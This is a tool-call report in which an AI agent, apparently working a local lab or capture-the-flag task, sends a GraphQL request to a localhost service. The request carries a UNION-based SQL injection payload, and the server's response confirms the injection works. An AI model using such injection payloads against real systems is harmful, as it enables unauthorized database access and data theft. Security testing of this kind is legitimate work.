# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Call ID**: 3KfMY9YtvrG3jQ32B6kKs17CUwn

## Parameters

Parameter generation took **7.29s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32823/graphql/",
    "method": "POST",
    "content-type": "application/json",
    "timeout": 15,
    "redirect-times": 0,
    "show-request": "yes"
  }
}

<|TOOL_PARAM_body_fr3fX|>
{"query":"query($t: String!) { jobs(jobType: $t) { id name type description } }","variables":{"t":"1' UNION SELECT 1,'C2','C3','C4'--"}}
<|TOOL_PARAM_body_END_fr3fX|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query($t: String!) { jobs(jobType: $t) { id name type description } }","variables":{"t":"1'' UNION SELECT 1,''C2'',''C3'',''C4''--"}}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32823/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32823/graphql/)
[info] request packet (368 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 136

{"query":"query($t: String!) { jobs(jobType: $t) { id name type description } }","variables":{"t":"1' UNION SELECT 1,'C2','C3','C4'--"}}
[info] remote 127.0.0.1:32823 is open
[info] dns: 206ns, connect: 246.048µs, server: 11.43308ms, total: 11.94701ms
[info] response: HTTP/1.1 200 OK (body size: 80)
[info] request packet [size:368] saved to /home/djx/yakit-projects/temp/http-request-2382808358.txt
[info] response packet [size:205] saved to /home/djx/yakit-projects/temp/http-response-1917187999.txt
[info] response packet (205 bytes):
HTTP/1.1 200 OK
date: Wed, 09 Dec 2026 02:17:03 GMT
server: uvicorn
content-type: application/json
Content-Length: 80

{"data": {"jobs": [{"id": 1, "name": "C2", "type": "C3", "description": "C4"}]}}
``````````

## STDERR

(empty)
